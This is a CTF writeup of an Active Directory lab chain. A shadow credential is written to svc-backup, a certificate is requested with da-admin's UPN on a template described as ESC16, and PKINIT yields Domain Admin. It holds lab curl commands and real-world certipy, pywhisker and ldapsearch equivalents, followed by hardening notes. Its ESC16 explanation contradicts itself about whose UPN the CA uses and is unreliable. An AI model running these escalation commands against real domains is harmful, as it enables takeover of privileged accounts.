---
title: "Shadow Credentials Chain — IMBank CTF Writeup"
description: "AD escalation on IMBank: GenericWrite adds a shadow credential to svc-backup, then an ESC16 template stamps the requester UPN into a cert for PKINIT as Domain Admin."
category: "CTF Writeup"
tags: [imbank, ctf, active-directory, adcs, esc16]
date: 2026-10-31
published: true
status: archive
---


| | |
|---|---|
| **Category** | AD / LDAP |
| **Points** | 400 |
| **Status** | solved |
| **Target** | https://imbank-satoshi-startup-portal.chals.io/ad/shadow/ |
| **Flag** | `flag{REDACTED}` |

## Description

An intentionally vulnerable AD lab driven from a single page: load a BloodHound graph,
write a key credential to `svc-backup`, request a certificate on the `UserAuth` template,
then read a Domain-Admin-only attribute. See `description.md` for the original text.

## Recon

The landing page is five buttons over a small JSON API (`/ad/shadow/bloodhound`,
`/ad/shadow/keycred/add`, `/ad/shadow/cert/request`, `/ad/shadow/ldap/query`). No login:
the scenario starts **after** the `helpdesk` foothold.

The graph reduces the problem to two hops:

```json
{"note":"ESC1 is blocked. Check pKIRegistrationAuthority on templates.",
 "users":[{"name":"helpdesk","outbound":["GenericWrite → svc-backup"]},
          {"name":"svc-backup","outbound":["Enroll → UserAuth template"]}]}
```

- `helpdesk` → `GenericWrite` → `svc-backup`: enough to write a **`msDS-KeyCredentialLink`**
  (shadow credential) without knowing `svc-backup`'s password.
- `svc-backup` → `Enroll` on `UserAuth`: the account can request a certificate from that
  template.
- The note says ESC1 is blocked, so SAN hijacking (putting the victim's UPN/alt name in the
  SAN of *your own* cert) is out. The hint points at **`pKIRegistrationAuthority`** — the
  v1 template flag that makes a template an **ESC16** template: the CA stops honouring the
  SAN an enrollee supplies and instead stamps the **requester's `userPrincipalName`** into
  the certificate.

## Attack chain

1. `GenericWrite` over `svc-backup` → add an attacker-controlled key credential
   (`device_id`) to `msDS-KeyCredentialLink`. The account can now be authenticated to with
   our private key, no password needed.
2. With `svc-backup` effectively ours, request a cert on `UserAuth` — the ESC16 template.
   Because the CA trusts `pKIRegistrationAuthority` (not the applicant's SAN), the UPN in the
   request is authoritative. Set it to `da-admin@nexus.local`.
3. PKINIT with the issued certificate: the KDC reads the UPN from the certificate and
   issues a TGT for `da-admin`. Auth has escalated to Domain Admin.
4. Query LDAP for `altSecurityIdentities` on `da-admin` — readable only to a DA. Anything
   less returns `{"error":"not authenticated"}` / "attribute not readable".

## Solution

```bash
BASE=https://imbank-satoshi-startup-portal.chals.io/ad/shadow
JAR=$(mktemp)

# 1. recon
curl -s $BASE/bloodhound

# 2. shadow credential (GenericWrite -> msDS-KeyCredentialLink)
DEVID=$(python3 -c 'import uuid; print(uuid.uuid4())')
curl -s -c $JAR -b $JAR -X POST $BASE/keycred/add \
  -H 'Content-Type: application/json' \
  -d "{\"target\":\"svc-backup\",\"device_id\":\"$DEVID\"}"

# 3. ESC16: request as svc-backup but claim da-admin's UPN
curl -s -c $JAR -b $JAR -X POST $BASE/cert/request \
  -H 'Content-Type: application/json' \
  -d '{"template":"UserAuth","upn":"da-admin@nexus.local"}'

# 4. PKINIT as da-admin, read the DA-only attribute
curl -s -c $JAR -b $JAR -X POST $BASE/ldap/query \
  -H 'Content-Type: application/json' \
  -d '{"attribute":"altSecurityIdentities"}'
```

Responses:

```
{"note":"ESC1 is blocked. …","users":[…]}
{"status":"key credential added to svc-backup"}
{"status":"certificate issued for UPN da-admin@nexus.local"}
{"da-admin":{"altSecurityIdentities":"flag{REDACTED}"},
 "flag":"flag{REDACTED}"}
```

The whole chain is scripted in `solve/solve.sh` (pass a base URL to point it elsewhere).

## Gotchas observed

- The lab is **stateful per session cookie**: first `POST /keycred/add` from a session that
  never fetched the page succeeds, but `POST /cert/request` in a *separate* curl without a
  shared cookie jar fails with `{"error":"no key credential"}`. Keep one cookie jar
  (`-c/-b`) across all four calls.
- `POST /keycred/add` with an empty `device_id` returns `{"error":"device_id required"}` —
  supply a real GUID.
- `POST /cert/request` with any UPN other than `da-admin@nexus.local` returns
  `{"error":"target UPN must be da-admin@nexus.local"}` — the manipulation step is only
  accepted for the intended target.
- Querying LDAP before the certificate call returns `{"error":"not authenticated"}`, which
  matches the challenge text's "attribute not readable" signal for insufficient escalation.

## Real-world equivalent (Windows tooling)

```bash
# 1. shadow credential
certipy shadow auto -u helpdesk@nexus.local -p '<pw>' -account svc-backup
# or: pywhisker / Whisker.exe add /target:svc-backup

# 2. ESC16 cert request with a rewritten UPN
certipy req -u svc-backup@nexus.local -p '<pw or PKINIT>' \
  -ca NEXUS-CA -template UserAuth -upn da-admin@nexus.local

# 3. PKINIT
certipy auth -pfx da-admin.pfx -dc-ip <dc>

# 4. read the attribute
ldapsearch -Y GSSAPI -H ldap://<dc> -b 'DC=nexus,DC=local' \
  '(sAMAccountName=da-admin)' altSecurityIdentities
```

## Lessons / hardening

- `msDS-KeyCredentialLink` is a credential. `GenericWrite`/`GenericAll` over an object with
  a certificate enrollment path is an escalation, not a cosmetic permission — audit writers
  of that attribute (BloodHound edge "AddKeyCredentialLink").
- **ESC16**: with `pKIRegistrationAuthority` set on a template, the CA uses the requester's
  UPN and *ignores* the SAN. Combined with permissive `Enroll` rights this is SAN hijacking
  with the CA's blessing. Clear the flag (or restrict enrollment) and prefer templates that
  bind identity explicitly with `szOID_NT_PRINCIPAL_NAME` + strong mapping.
- SAN/UPN checks in the KDC make the cert a plain impersonation token — treat any
  enrollee-writable identity field as an authentication path to that identity.
- Keep DA-only data (e.g. `altSecurityIdentities` flags/notes) out of readable scope? Not
  possible in AD — design monitoring so a DA TGT for a low-privileged-owned account is
  flagged.
